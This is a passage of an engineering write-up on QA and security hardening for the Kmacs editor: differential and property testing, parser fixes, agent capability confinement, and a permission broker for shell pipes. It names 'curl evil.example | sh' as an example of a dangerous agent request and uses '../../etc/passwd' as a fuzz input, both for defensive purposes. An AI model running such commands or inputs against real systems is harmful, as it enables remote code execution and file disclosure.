rather than against expectations, and the difference in what that finds is the
point.

**The buffer, against a Python string.** Random sequences of transactions,
undos and redos, comparing the text after *every* step. A rope bug is silent
data corruption — nothing tells you, and the file on disk is already wrong. The
model is deliberately stupid; where the two disagree, the fast one is wrong.
4,837 states, no divergence.

**Rebase, against a marked region.** `core-rebase-transaction` forwards an
agent's stale edits through everything committed since, which is the most
arithmetic-heavy path in `core.c`, and a bug in it is silent in the same way:
the edit lands, just in the wrong place. The property is stated as a sentinel —
put a unique mark in the old text, commit edits that avoid it, rebase onto the
mark's *old* offsets, and check the mark is what got replaced. 750 rebases, no
divergence.

**The journal, against itself.** Replay reproduces the buffer byte for byte;
and a journal cut off mid-write — which is what a journal from a crash *is* —
recovers to a state the session was **actually in**, checked against every
recorded intermediate state, rather than to a buffer that is subtly wrong and
looks fine. 84 truncations, 96 corruptions and 8 hostile headers: no crash, no
hang, and nothing recovered to a state that never existed.

**The regex engine, against Python's.** This is the one that found something,
and it is worth saying what kind of thing it was. Not a crash and not a wrong
answer — a *different* answer, in the corner where a quantified group's body can
match empty:

```
/(x{0,3}|a)*/  on "aaa"     was  one match of "aaa"     now  four empty matches
/(a{0,2}|b)*/  on "aab"     was  one match of "aab"     now  "aa", then empty
```

The cause is one line. A repeat has to stop somehow when its body matches
nothing, or `(a*)*` spins forever, and the obvious way to stop it is to *reject*
the empty iteration. That terminates — but it also sends the matcher back to
look for a non-empty way through the body, which changes what the pattern
means. Every Perl-family engine, which is every engine a user has met, ends the
loop instead. The fix keeps the same termination guarantee and gets the standard
semantics: an iteration that consumed nothing ends the loop rather than being
refused.

It matters because `replace-all` is built on the match list. A search that finds
a different span than the user's mental model is a search that rewrites the
wrong bytes — and no test written from the same head as the engine would ever
have asked. 800 patterns now agree, with the only remaining disagreements being
patterns the step budget refuses as too complex, which is that budget working.

### The same byte offset, two answers

LSP speaks `(line, character)` with `character` counted in utf-16 code units by
default; the buffer is flat bytes. That conversion is a function with exactly
one right answer, which makes Python a sound oracle for it — unlike merge,
where two correct implementations legitimately differ. Every byte offset in a
text, both directions, both encodings, against `.encode("utf-16-le")`: 30,000
conversions, and every well-formed one already agreed.

What did not agree was the *ill-formed* case, and it turned out not to be a
rounding preference:

```scheme
(lsp-position-of-byte "🎉z" 2 "utf-8")    ; was (0 2)
(lsp-position-of-byte "🎉z" 2 "utf-16")   ; was (0 2)
```

Offset 2 is inside the emoji. Under `utf-8` that column 2 means *two bytes in* —
still inside the character. Under `utf-16` it means *past the whole emoji*, byte
4. The same buffer offset addressed two different points in the text depending
on which encoding the server had negotiated, and `lsp-incremental-changes`
reports the position while applying the replacement at the raw byte, so a
divergence there desynchronises the server's mirror permanently and quietly.

The reverse direction had the sharper version of it. Under `utf-8` the
`character` is a byte count **the server chooses**, so a server that counts
codepoints — or that simply has a bug — hands back an offset inside a
character, which is then edited:

```scheme
(lsp-byte-of-position "🎉z" 0 2 "utf-8")  ; was 2, mid-character
```

That writes a stray continuation byte to the file. It is the
selection-boundary defect exactly, arriving over the network instead of from an
undo. Both directions now snap to the start of the containing character — the
rule the rest of the editor already follows — including the half of a surrogate
pair, which used to round up while everything else rounded down.

### One-and-a-quarter seconds a frame

Measuring the fix turned up something larger than the fix. Both conversions
found the lines by scanning from byte zero, so each was O(file). That is
invisible for a jump-to-definition, and `lsp-forward-diagnostic` does two of
them **per diagnostic** — on the render path, via the view's diagnostic
overlay, and only when the buffer is ahead of the server, which is to say the
entire time you are typing.

```
200 KB, 150 diagnostics      1246 ms per frame
```

Not slow. Hung, on a file size that is not unusual, in the window where the
editor most needs to feel alive.

The line starts are now computed once per text and cached under the string's
identity — these are snapshots, so a fresh object means a distinct value.
**Two** entries, not one, because that loop alternates between the pre-edit text
and the current one on every iteration and a single entry would miss every
time. Conversions fell to 1 ms, which left the scan itself as the whole cost:
89 ms per frame on a 1.3 MB file, because `core-buffer-text` is a fresh object
each frame and its index cannot carry over.

Finding newlines in a byte string is a `memchr` loop, and this is the latency
clause of the boundary rule doing its job rather than being reached for, so it
became `core-line-starts` — the *only* native part, a pure function of a string
with no resource authority of its own. The Scheme scanner stays as the
definition of the answer and a test asserts the two agree exactly.

```
                        200 KB      1.3 MB
before                  1246 ms     hung
cached index              24 ms       89 ms
core-line-starts         2.6 ms      2.6 ms
```

Flat in file size, which is the property that actually matters.

### Thirty-two procedures nobody could press a key to reach

The LSP migration is described above as complete, and it was: transport,
framing, positions, lifecycle, incremental sync, diagnostics, navigation,
hover, rename, code actions, formatting, completion, symbols. Thirty-two
signed procedures, a 28-step plan, its own test suite.

**Zero commands. Zero key bindings. Nothing that started a server.**

Every one of them was reachable by an agent through `invoke-tool`, or by a
human typing an eval expression. That is the whole gap between a finished
subsystem and a feature, and it is invisible to a test suite: every test called
the procedures directly, so all of them passed.

`config/plugins/65-lsp.scm` closes it — a server registry per filetype,
autostart on open, eleven commands, and a leader on `space L`. Writing it
turned up four defects that only exist at the seam:

**Three were mine, and testing found each one.** The first draft called ten
procedures with no arguments when every one of them takes a filetype — so the
thunk is handed the resolved filetype now, rather than each command
re-deriving it. It invented a `space` leader when the real one is a literal
`" "` bound to `extension-leader`, and used `l`, which is `downcase`. And it
forgot `add-hint-mode`, so the new leader opened onto a blank which-key bar —
the one thing that makes a leader discoverable, missing from the leader whose
entire purpose was discoverability.

**One was in `lsp.scm`, and it made the feature unusable on the machine most
people have.** `lsp-ready?` asked whether *every* instance for a filetype was
ready. That reads as the stricter, safer answer and is neither — a request
routes to one instance through `lsp-id-of`, so the others are not a
precondition for anything. What it actually did: a server that fails to spawn,
the ordinary case where it is not installed, leaves an entry that is never
ready, and from then on every healthy instance for that filetype is reported
not-ready and every request refused. Installing the server did not help.
Neither did restarting the server, because `lsp-stop` asked a dead job to shut
down, and the raise escaped before the line that forgets it. Only restarting
the editor helped. Both fixed; `space L !` recovers now, which the test proves
by taking that exact path.

**And one was about when, not whether.** The handshake completes on the event
loop, well after the file is open, so there is no moment during `open-file`
when the document can be announced to the server. Doing it from the initialize
callback does not work either — that runs with no current client, so "the
current buffer" means nothing there. The announce hangs off `request-complete`
instead, which runs after every client request in that client's own context:
the first keystroke after a server comes up announces the buffer. Diagnostics
appear from ordinary editing rather than only after you make an LSP request,
which is the difference between the feature working and appearing not to.

### A searcher that knows whether it reports columns

`path:line:column:text` and `path:line:text` cannot be told apart when the text
itself begins with digits and a colon. `grep` reporting

```
f.c:5:42: warning here
```

looks exactly like `rg` reporting a match at column 42, so the parser guessed
wrong: it put the cursor 41 columns along and cut `42: ` off the front of the
preview.

The guess was never necessary. The loop that runs the searchers already knows
which one it ran — it simply was not telling the parser. Each template now
declares whether its output carries a column, the two built-ins declare it
truthfully, and a searcher registered by someone else still guesses, which is
what every template got before.

### Only propose should not mean propose without end

`readonly` grants `propose-edits`, which is the point of the profile. It also
means a confined client can create a buffer — each proposal forks one — from a
profile that is not granted `core-buffer-create`.

Measured before deciding, because the obvious framing is the wrong one. A fork
shares structure with its source, so **two and a half thousand proposals over a
121 KB buffer cost 0.72 MiB**. This is not a memory exhaustion, and capping it
as though it were would be a number picked to look prudent.

What they actually cost is the user. A pending proposal renders into their
buffer every frame and stays until a *person* answers it — 600 of them is 9 ms
a frame, and creating 2,000 takes 659 ms because the registry insert is linear.
Unlike a big string or an expensive regex, which a confined client can also ask
for, the cost of a proposal is permanent and lands on someone else.

So the bound is stated as what it is: a pending proposal is a claim on the
user's attention, and one client may have 64 of them outstanding. It is an
option rather than a constant, and it is counted **per client** — a global cap
would let one agent fill the table and deny the user, or a second agent, the
ability to propose at all, which is a worse hole than the one it closes.
Answering a proposal returns the budget.

### Keeping the harnesses

The harnesses that found everything above now live in `phase2/qa/`, because the
harness is worth more than the finding. A written test asserts an answer
somebody already knew; a harness asks a question nobody had asked, and it can
be re-asked with a new seed after every change.

They are too slow for `make test` at volume — ninety seconds — so `make qa`
runs them in full and `make test` runs two cases of each. That smoke pass is
not a weaker test, it is a different one: **test code that is not run stops
working.** One of these had already rotted between sessions — the view model
gained a field, the harness kept building the old shape, and it crashed on
import the next time anyone reached for it. Two cases of everything on every
`make test` turns that into a build failure the day it happens.

Packaging them properly turned up three things worth fixing:

- They located the editor by absolute path, which is fine in a scratchpad and
  wrong in a repository. Anchored to the harness's own location instead.
- `differential_paint` read its frames from a **recorded dump**, which is the
  same rot in slower motion: a dump goes stale the moment the view model
  changes, and a stale dump is a test that quietly stops covering what it
  names. It captures its frames from the editor under test now.
- `fuzz_parsers` spawned an editor per case — sixty-two seconds, which is the
  difference between a harness that runs on every change and one that runs when
  somebody remembers. Batched into one process per parser: **2.4 seconds for
  the same 1,950 parses.** Batching costs the ability to say which case failed,
  so a failing batch is re-run one case at a time; the slow path is only ever
  paid on the way to a real finding, and it still names the input.

And one thing worth fixing that the packaging exposed by accident. Breaking a
parser to check the re-run path broke the *image load* instead, so every probe
was skipped and the sweep reported success **on zero parses**. That is the
"passes by doing nothing" failure again, wearing a different hat — it now
treats nothing-checked as a failure.

### The pass over the fixes

A campaign that changes eight files leaves eight files nobody has QA'd. So the
last pass targeted only what this one had touched, on the principle that a fix
is the most recently written code in the repository and therefore the least
examined.

It found one defect, in a fix from the day before.

**The git rename fix handled only half the renames.** Switching to
`--porcelain -z` meant consuming a second record for a rename, and the parser
checked the `R` in column zero. Git's table puts the rename marker in *either*
column — `R ` is renamed in the index, ` R` and `DR` are renamed in the work
tree — so for those the old-path record was never consumed and became the next
entry:

```
 R new.txt\0old.txt\0   parsed as   (" R" "new.txt")  ("ol" ".txt")
```

A garbage row in the status view whose stage action ran `git add -- .txt`. A
real repository will not produce ` R` on demand, which is why the test supplies
the record stream directly rather than trying to coax git into it.

Three more were latent rather than live, and worth closing anyway:

- **The line-index cache had an invisible precondition.** Keying on object
  identity silently adds "and do not mutate it", which no call site can see.
  Nothing in the image mutates a string and `string-set!` is granted to no
  profile, so it held — but the length is now stored beside the index, which
  catches every mutation that inserts or deletes. An in-place overwrite of the
  same length would still slip past, and nothing does that.
- **A required parameter declared after an optional one** was accepted, then
  meant something other than what it read as, surfacing as s7's own
  `wrong-number-of-args` from inside the wrapper. Refused at load time now,
  where it is written.
- **`core-line-starts` had been compared against nine hand-picked shapes.** It
  is a `memchr` loop over arbitrary bytes, so it is now fuzzed against the
  Scheme scanner over 1,200 random byte strings full of NULs and high bytes,
  under AddressSanitizer.

One thing the pass confirmed rather than fixed, and it is a better result than
the fix that produced it: **every int64 survives a JSON round trip exactly** —
including 2^53+1, where a double has already lost — and everything beyond int64
raises. s7 has no bignums, so refusing what cannot be represented is the only
answer that is not silent corruption.

### What is checked, and how

The subsections that follow are individual findings. This is the map, because
"it has tests" is not a useful claim on its own — what matters is which
question each kind of test can answer.

**Differential, against a second implementation.** The strongest kind, and the
only one that finds a *different* answer rather than a wrong one. The buffer
against a Python string model; `core-rebase-transaction` against a sentinel;
the regex engine against Python's `re`; three-way merge against GNU `diff3`,
but only where diff3 is a sound oracle; LSP position conversion against
`.encode("utf-16-le")`; JSON against Python's `json`, once it was clear which
of the two was the lenient one; incremental repaint against a full repaint
through a modelled terminal; the ghost of a proposal against where accepting it
actually lands.

**Property, checked after every step.** For the things with no second
implementation. Selection endpoints stay on character boundaries through random
key sequences; `replace-all` leaves the buffer well-formed UTF-8 whatever the
pattern; fold lists stay sorted, disjoint and merged; a macro replay does what
pressing the keys does; window layout stays a tree; operators are inverse or
idempotent but never confused for each other. 46,152 cases in a quarter of a
second, in one image.

**Breadth, over the whole signed surface.** All 231 callable signed procedures
handed type-correct nonsense, to establish only that the surface is *total* —
raising is fine, crashing or hanging is not.

**Concurrency and durability, with real processes.** Journal truncation and
corruption; the supervisor against SIGKILL; eight sessions writing one shared
register while four read it.

Two disciplines make the numbers mean anything, and both were learned the hard
way here. **Every suite has a fault injected into it** to prove it can fail —
several were worth nothing until that was done, most memorably a proposal test
that an off-by-one sailed straight through because it was exercising the C path
while the bug was in the Scheme one. And **blocks that drive state count their
own effects**, failing if a counter is zero, because a property that passes
because nothing happened is worth exactly as much as no property.

Not covered to this depth, and honest about it: tree-sitter's own parsing (the
spans it produces are checked, its correctness is upstream's), the ACP and tmux
integrations beyond their own suites, and the multi-session workspace switcher
beyond its written tests.

### Two sessions writing the same register

A shared register is how separate Kmacs sessions hand each other state, so two
of them writing at once is the normal case rather than the exotic one. The
write is `mkstemp` → `fsync` → `rename` → `fsync` on the directory, which POSIX
makes atomic — but "the code looks atomic" and "a reader never sees half a
value" are different claims, and only the second one matters.

Eight concurrent writers, twelve rounds each, four readers polling throughout.
The payloads are deliberately **different lengths** — a torn write between two
values of the same size is invisible, one between ten bytes and two megabytes
is not — and each writer owns a distinct byte, so any mixture is detectable on
sight. 864 complete reads across three runs: every one was exactly a value
somebody wrote, no staging files left behind, and the surviving register whole.

Removing the `rename` and writing straight to the target produces 87 torn reads
immediately, which is how the clean result earns belief.

The name check is a strict allowlist rather than a blocklist, and it holds:
`../escape`, `/abs`, `a/b`, `.`, `..`, an embedded NUL, a 200-byte name and a
name with a space are all refused, and nothing was created outside the register
directory. Configuring the directory at all requires it to be owner-only first.

### The sweep wrote a file into the repository

Worth recording because it is the failure the sweep itself was built to find,
turned back on the sweep.

Several signed procedures take a *path* and create a file there. The sweep
feeds every string parameter its garbage, so `journal-ledger-enable` was called
with `"x"` — and quietly dropped a 41-byte ledger named `x` into the source
tree, which then went into a commit. It was caught by reading `git status`
before the next one, not by anything in the suite.

The fix is not another skip list. A list has to stay complete forever, and the
last thing this sweep taught was that mine was already wrong about which
procedures shell out. So the sweep now runs from a **throwaway working
directory** that is deleted afterwards, and the test then asserts the source
tree has no untracked files — a guarantee rather than an enumeration. Both
halves are verified: touching a stray file in the tree fails the run by name.

The same argument list also contained `../../etc/passwd`, which is the point of
including it, and nothing was created there.

### Every signed procedure, called with nonsense

The signature registry is the editor's entire public surface — 267 entries
across every module — and it is also a machine-readable description of *how to
call each one*. That makes a breadth sweep possible that no hand-written suite
would reach: walk the registry, build arguments satisfying each declared type,
and call.

The bar is deliberately low and deliberately absolute. A procedure handed an
offset past the end of the buffer, an empty string where a name was wanted, a
negative count, 200 bytes of padding or `../../etc/passwd` may do anything it
likes **except** take the process down or fail to come back. Agents reach this
surface through `invoke-tool`, so "raises cleanly" is a fine answer and a
segfault is the session's other clients losing their unsaved work.

1,567 calls across 231 procedures. Nothing crashed, nothing hung.

Two things had to be got right for that number to mean anything:

**The sweep was running shell commands.** Four signed procedures take a shell
command as a string — `pipe-selections`, `pipe-to-selections`, `spawn-job`,
`spawn-process` — and the sweep was cheerfully feeding them its garbage. They
are skipped now, and their *confinement* is asserted directly instead, which is
the question that actually matters: `readonly` reaches none of the four, and
`spawn-job`, `spawn-process` and `core-capture` are not in `editor` either.
Only the two pipes are, which is the point of a pipe. That check is the same
shape as the `unlet`-to-`system` escape that was once open here.

**A sweep can pass by doing nothing.** A call that empties the buffer would
make every later call a trivial no-op, so the buffer and selection are restored
between procedures.

Both failure modes are verified by injection: granting `pipe-selections` to
`readonly` is reported by name, and a procedure rewritten to loop forever hangs
the sweep — which is why it runs under a `timeout`, so a hang fails the build
instead of stalling it.

What this cannot check is whether the answers are *right*. That is what the
property suite and the differentials are for; this one checks that the surface
is total.

### A contract with no way to say "optional"

`define-signature` wraps a procedure and **replaces its rootlet binding**, so
every caller goes through the arity check — including the editor's own Scheme,
not just agents coming in over the wire. And the parameter vocabulary had no
way to mark one optional.

Four procedures were written with `. rest` anyway. The signature won, silently,
every time:

```scheme
(investigation-export root)   ; contract-violation: expected 0 argument(s), got 1
(register-typed-entries)      ; contract-violation: expected 1 argument(s), got 0
```

So an investigation could only ever be exported if it was the *active* one,
though the code was written to take a root — and `register-typed-entries`
carried the doc string "omit only in direct Scheme calls", describing something
that could not work from anywhere, because there are no callers that bypass the
wrapper.

Nothing was broken at runtime, since every live call site happened to pass the
arity the signature demanded. That is what made it worth fixing rather than
shrugging at: the disagreement was silent, and the next person to add an
optional parameter would have got the same treatment.

A trailing parameter may now be marked `optional`; the check accepts a range,
still refuses extra and wrong-typed arguments, and the agent-facing tool schema
stops advertising an optional parameter as required.

With that, `investigation-export` on a named root is reachable, and the graph
round trip it enables is now checked: every node, every relation, every label
and kind survives export → import → export. Losing that is losing the user's
notes.

### Staging a file whose name is not English

`git status --porcelain` runs paths through git's own C quoting whenever
`core.quotepath` is on — which it is by default. So a file with any byte over
0x7f does not arrive as its name:

```
 M "caf\303\251.txt"
R  original.txt -> renamed.txt
```

The parser took everything after column three as the path, shell-quoted it, and
handed it to `git add --`, which answered `fatal: pathspec ... did not match
any files`. **Pressing stage on a file whose name is not pure ASCII did nothing
at all, and said nothing.** A rename failed the same way by a different route,
arriving as the single path `old.txt -> new.txt`.

`--porcelain -z` never quotes — it terminates records with NUL, which cannot
occur in a filename — and emits a rename as two records, new path first. The
NUL bytes survive `core-capture` because s7 strings are byte strings, which is
the same property the whole editor is built on.

The test asserts the thing that actually matters rather than the parse alone:
every parsed path is fed back to `git add --`, and since git is silent on
success and loud on a bad pathspec, its output *is* the assertion.

### Two surrogates and a number JSON cannot write

`json.scm` is the LSP wire, so everything a language server says arrives
through it. A parser is also the one place in an editor where the input is
chosen by somebody else, which makes the malformed cases matter as much as the
well-formed ones.

Round-tripping random values through `json.dumps` → parse → serialize →
`json.loads` found three things, and **two of them were the oracle being
wrong**: Python's `json` accepts `NaN`, `Infinity` and lone surrogates, none of
which are JSON. Kmacs refused all three and was right to.

What was left:

```scheme
(json-parse "\"\\ud800\\u0041\"")  ; was "⑁"  -- and the A was eaten
(json-parse "\"\\udc00\"")         ; was three bytes of invalid UTF-8
```

A surrogate is half of a character and is never one on its own. The parser
required a `\u` to follow a high surrogate but never checked that what followed
was a **low** one, so it fed whatever came next to the pairing arithmetic and
got a plausible-looking wrong character. And a low surrogate arriving *first*
was not examined at all — it went straight through the UTF-8 encoder and into
the buffer as bytes no decoder accepts. Both silent; both the mojibake class.

The other one is worse in a quieter way:

```
1e400  →  +inf.0  →  written back out as the text "+inf.0"
```

`number->string` writes every number Scheme has, and JSON has four of them. One
oversized number from a language server made the editor emit a frame that no
JSON parser can read — which does not fail near the cause, it desynchronises
the connection. `json-parse` now refuses a literal that overflows, and
`json-serialize` refuses infinities, NaN, exact ratios (`1/3` writes as `1/3`)
and complex numbers, rather than emitting text that looks like a number and is
not one.

### Thirty-eight thousand checks in a quarter of a second

The modules that are pure enough to hammer — fuzzy matching, folds, registers,
marks, brackets, movement, macros, window layout — are checked by a property
suite that runs **in one image** rather than one process per case. That is the
whole reason the volume is affordable: 38,215 generated cases in 0.24 s, which
is cheap enough to sit in `make test` and run on every change.

The properties are the interesting part, not the count:

- **movement** — from *every byte* of a deliberately multibyte buffer, every
  movement command must leave both ends of every selection on a character
  boundary and inside the buffer. A cursor that stops mid-character is not a
  display glitch; the next insert splits the character.
- **macros** — replaying a recording must do what pressing the keys does. That
  is the entire contract and it is directly checkable.
- **folds** — the stored list is always sorted, disjoint and maximally merged,
  every reader assumes it, and nothing re-checks. Plus: a requested range must
  still be *covered* after merging, which is the part merging could lose.
- **fuzzy** — the oracle is "is the query a case-insensitive subsequence",
  written out longhand in five obvious lines next to the property, because an
  oracle that shares the implementation's cleverness only proves the cleverness
  agrees with itself.
- **windows** — every operation leaves the layout a tree, `window-buffers`
  always has one entry per window naming a live buffer, and closing repeatedly
  reaches exactly one window.

A suite that cannot fail is worth nothing, so four independent faults were
injected — a fuzzy matcher that advances the query on a miss, a fold lookup
that excludes its own start byte, a `backward-character` that steps one byte
instead of one character, and a macro recorder that drops two keys instead of
one. All four were caught, with 7,866 failures between them.

### The property is wrong more often than the code is

Worth stating plainly, because it is the main thing this campaign taught. Of
roughly a dozen property failures across it, **ten were the property**:

- asserting `downcase` and `trim` were identity when they are idempotent;
- asserting `dedent` was idempotent when it reaches a fixed point;
- asserting a merge that takes "ours" reconstructs `mine`;
- using `diff3` as a general oracle when it conflicts on adjacent independent
  changes;
- expecting Python's `json` to reject what strict JSON rejects, three times
  over;
- asserting a fold's own start byte reads as hidden, when it is deliberately
  still painted;
- asserting it about the *requested* range rather than the merged one;
- calling `stop-macro-recording` directly, with no stop key for it to drop;
- and two harness bugs of my own — a `do` loop whose termination test re-rolled
  its limit every iteration, and 40 window closes for 400 splits.

The real defects survived that scrutiny because they were crashes, or because
an independent reference disagreed and stayed disagreeing once the reference
was checked. The discipline that falls out: when a property fails, suspect the
property first, and only reach for the code once the property has survived
being read back carefully.

### Half of a decision

`readonly` grants `propose-edits`, which is the point of the profile: a
confined agent offers edits and a person adjudicates them. It also grants
`reject-proposal`, on the reasoning that withdrawing an offer is not an edit —
the source buffer never changes.

Nothing checked *whose* offer.

```scheme
;; the user leaves work pending
(propose-edits "careful-refactor" "human" '((0 5 "ALPHA")))

;; a confined agent, from `readonly`
(reject-proposal "careful-refactor")   ; => "careful-refactor"
```

Gone: the proposal and the fork buffer holding it, with nothing raised and
nothing recorded. A confined agent could clear the user's pending work, or a
competing agent's, one call of `reject-proposals` at a time — and the operation
that destroyed it is the one nobody classified as destructive because it left
the source buffer alone.

The rule now: **withdrawing your own proposal is not adjudication; rejecting
someone else's is.** Accepting and rejecting are the two halves of one
decision, so a client that cannot make one must not be able to make the other.
A proposal records the client that created it and `reject-proposal` refuses any
other caller that lacks `accept-proposal`; `reject-proposals` checks the whole
set before withdrawing any of it, because rejecting three and then refusing on
the fourth is the worst of both answers.

The recorded identity is the **client**, not the `author` string, because
`author` is an argument. A confined caller picks it, so authorizing on it
authorizes on nothing — the test proves that by having the agent propose under
the human's name and still be refused.

Why it survived: the existing confinement test had the readonly client reject a
proposal *it had created*, which is exactly the case that should work. One
client in a test is one principal, and a permission that depends on which
principal is asking cannot be tested with one.

### Proposals, checked with a sentinel rather than a second calculation

The rest of the proposal machinery came out clean, and it is worth saying how,
because the obvious oracle here is the wrong one. Reimplementing the rebase
arithmetic in Python would only prove that the same head agrees with itself.

So the base text is a sequence of **unique tokens**. A proposal replaces one
token's span; the user's intervening edits replace others. The expected result
is then a string substitution with no offsets in it anywhere — and an editor
that is off by a single byte disagrees with it. 700 outcomes across five seeds:
accepts land where the token was, accepts over a touched span refuse and leave
both the buffer and the pending proposal intact, unaccepted proposals change
nothing, rejects clean up their fork, and a batch is all-or-nothing.

That test was initially worth less than it looked. An injected off-by-one in
`proposal-forward-point` did not fail it — because accepting goes through
`core-rebase-transaction` in **C**, while the ghost's position comes from
`proposal-rebase-overlay` in **Scheme**. Two implementations of the same
arithmetic, and nothing compared them: a disagreement would show the user the
edit in one place and put it in another. Cross-checking the overlay's reported
span against where the accept actually lands closes that, and the injected
fault is caught immediately once it does.

Six edges the generator cannot reach were checked by hand: a proposal named
after its own source buffer, an undo under a pending proposal (the ghost tracks
back and the accept still lands right), deleting the source buffer out from
under one, two proposals over the same span, and confinement in both
directions. All correct.

### A repaint that only draws what changed

The viewer writes only the rows that differ from the last frame. That is sound
exactly when a row's escape sequence leaves the terminal in the state a full
repaint would have — and the ways it can fail are invisible in the emitted
bytes and loud on screen:

- a row that ends without resetting SGR colours every row painted after it, and
  `\x1b[2K` erases with the **current** background in a real terminal, so the
  leak reaches blank space too;
- a row wrongly judged unchanged is never corrected, because nothing comes back
  to check;
- a shrinking frame leaves the previous frame's tail behind.

So the oracle is a full repaint of the same rows onto a terminal that knows
nothing, and the comparison happens after **every** frame rather than at the
end — a leak accumulates, and the frame that introduced it is the only one that
names it. That needs a terminal modelled well enough to tell the two apart,
which means tracking the SGR state **per cell**, since that is exactly where
these failures live.

The frames are the real thing: a session driven through the actual key handlers
with every overlay opened and then dismissed, dumped straight off
`render-view-window`, and replayed at four terminal sizes in both directions.
552 frames, no divergence — the diff is faithful.

A clean result from a differential is only worth as much as the harness's
ability to fail, so three faults were injected to check it: dropping the line
erase, removing one row's trailing reset, and making the comparison ignore
styling. All three were caught, each within a handful of frames. A trimmed
version of the check ships in `viewer-test.sh`, because the thing most likely
to break it is the next overlay someone adds.

### Refining the selection list

The selection list is the editor's working set, so the operations that
manipulate *that list* are what make multiple cursors a way of working rather
than a novelty. `split-selections` (`S`) cuts each selection on a separator
pattern — one selection per field — and `keep-selections` / `remove-selections`
(`space k` / `space K`) narrow the set to those that do or do not contain a
match. Splitting then replacing edits every field at once, which is the whole
point: the operators never learn that splitting exists.

All three are pure selection policy. They produce a new selection list from the
old one and the buffer text, commit no transaction, and therefore compose with
whatever operator follows. Two details keep them well-behaved: splitting drops
empty pieces (so `a,,b` yields two selections, not three) and leaves a
selection whole when the separator never matches, and a filter that would leave
*zero* selections reports and changes nothing, since an empty selection list is
not a representable state.

Keep and remove live under the extension leader rather than on `K`, which
normal mode already uses to extend a selection upward.

### Piping selections through commands

`|` feeds each selection to a shell command on stdin and replaces it with that
command's stdout, so `sort`, `tr`, `jq`, or any script becomes an editor
operation without the editor knowing anything about it. Every selection is
filtered and the results commit as one transaction, so a multicursor pipe is
undone by a single `u` — split a line on commas, pipe through `tr`, and each
field is rewritten independently in one step.

Two details make it behave: selection text is arbitrary buffer content, so the
POSIX single-quoting has to be exact (an apostrophe closes, escapes, and
reopens the quote), and a trailing newline the input did not have is dropped,
because filters like `sort` terminate their output with one whether or not the
input had it — adding it back would silently grow the buffer on every pipe.

Authority is the interesting part. The git surface is edit authority because it
only ever runs *specific* git subcommands; this runs an **arbitrary** command,
so granting it to a confined profile would hand that profile a shell. It is
therefore trusted-only — the allowlist-complement sweep keeps it out of both
confined worlds, and being Tier A it never projects to an agent tool schema
either. The tests assert both, including that the denied side effect really
does not occur.

### Piping to a command, and the clipboard that isn't a feature

Kakoune's answer to the clipboard is that there isn't one: you pipe a selection
to `xclip` and read it back the same way. That is exactly right here, and it
was worth taking further than the first version of this did.

The first version shipped a `clipboard.scm` — registered providers per
platform, `space y` / `space p`, an option holding a provider *name* so that
`set-option` (granted to the editor profile) could not become a confused deputy
handing out a shell. The security shape was sound. The *reason given for it*
was not: the header claimed a human at a terminal could not use `|`, because
`pipe-selections` is trusted-only. That is false, and testing it says so —

```
editor client evaluating pipe-selections directly:
  (capability-denied ("pipe-selections is not granted"))
editor client pressing | through the keymap:
  text: 'HELLO WORLD\n'
```

The *name* is denied; the *keystroke* works. Keymap dispatch applies the
closure stored in `*commands*`, which resolves its free variables in the
rootlet rather than in the caller's capability environment — the same
granted-procedure boundary that lets a readonly client read git status. A human
at a terminal has always had the pipe.

What the module was really buying was platform detection, and a copy that did
not destroy your text. That second one was a genuine gap, and it was in the
pipe, not the clipboard: we had only `|`, pipe-*through*, which replaces each
selection with the command's output. A command that writes nothing to stdout —
`xclip -in`, `wl-copy`, `notify-send` — therefore replaces the selection with
**nothing**. Copying to the clipboard would delete what you copied. Measured
directly: `| true` on an eleven-byte selection leaves a zero-byte buffer.

So the fix was the missing primitive rather than a module built around its
absence. `!` is **pipe-to**: send the selections, keep them, discard whatever
the command prints. Kakoune spells this `<a-|>`; the alt modifier is
unspellable here, because the viewer decodes escape-then-key as two keys, and
`!` is both free and the shell convention for "run a command". `|` already
covers the case Kakoune gives `!` to — a command ignoring stdin replaces the
selection with its output, which is insert-output by another route.

```
x ! wl-copy                    copy the line
x | wl-paste --no-newline      replace it with the clipboard
% ! notify-send "build done"   send the buffer somewhere
```

`clipboard.scm` is gone. The idiom is the feature — and since an agent can now
reach the pipe too, subject to the permission broker below, an agent asking for
the clipboard is `! wl-copy` with a human approving it, rather than a surface
built to avoid the question.

One deliberate divergence from Kakoune: the selections are joined with newlines
and the command runs **once**. Kakoune pipes each selection separately, which
for a filter is right and for a *sink* is a data-loss shape — a multicursor
copy would run `wl-copy` N times and keep only the last. Joining is also what
makes a multicursor copy paste back as lines.

Selection text is arbitrary buffer content arriving on a command line, so it
goes through the same POSIX single-quoting `|` uses, and a failing sink is
reported rather than swallowed, with the buffer untouched.

### Quoting for the shell, and the cost of writing it three times

Wrapping text for `sh -c` is one rule: single-quote it, and every apostrophe
inside becomes close-escape-reopen. Three modules had independently written that
as a fold building the answer with `string-append` per character, which is
**quadratic** — each append copies everything accumulated so far.

The sizes are not hypothetical. `pipe` quotes the *selection*, which can be the
whole buffer, and the magit surface quotes a whole patch. Quoting 32 KB took
4.4 seconds against 50 ms for 8 KB; the session is one thread, so that is 4.4
seconds in which nobody attached to it can do anything.

One `shell-quote` in `runtime.scm` now collects pieces and joins once, cutting a
piece only at an apostrophe. 32 KB went from 4.4 s to 0.03 s, and 200 KB of
nothing but apostrophes — the worst input there is — takes 0.9 s. The three
module spellings remain as one-line aliases, because they are what the plugins
and tests already call, and a test asserts they agree with each other and that
what the shell hands back is what went in.

### Asking a human: the permission broker

Granting the pipe to agents raised a question the capability system cannot
answer. A profile says *may this client name this procedure*, decided once when
the profile was written — and `sort` and `curl evil.example | sh` are the same
procedure with the same authority and are obviously not the same request. Every
agent client has closed that gap the same way: approve, deny, remember, or turn
the asking off. There is no reason an editor should be different.

`permissions.scm` is the broker between the two. A confined client asking for
something guarded gets `allow`, `deny`, or **`pending`** — and the supervisor
gets a picker with the four answers a person actually has:

```
allow once: agent: pipe tr a-z A-Z
allow always
deny
deny always
```

`permission-mode` is an ordinary option, so "stop asking me" is one
`set-option`: `ask` (the default), `allow` (auto-approve), `deny`.

Four things about it are decisions, not defaults.

**Pending is not blocking, and it cannot be.** The agent's request and the
human's answer arrive on the *same single-threaded event loop*, so a call that
waited for approval would freeze the editor the human needs in order to
approve it. Retry-after-approval is what falls out of that honestly: the caller
gets a distinguishable `permission-pending` error, and an "allow once" leaves a
**one-shot grant** for the retry to consume. That grant is keyed on the client
as well as the command, so approving something for one agent does not quietly
approve it for another.

**A keystroke is a human's intent; an expression is a program's.** `|` pressed
at a keyboard is not brokered, and `(pipe-selections "…")` evaluated over the
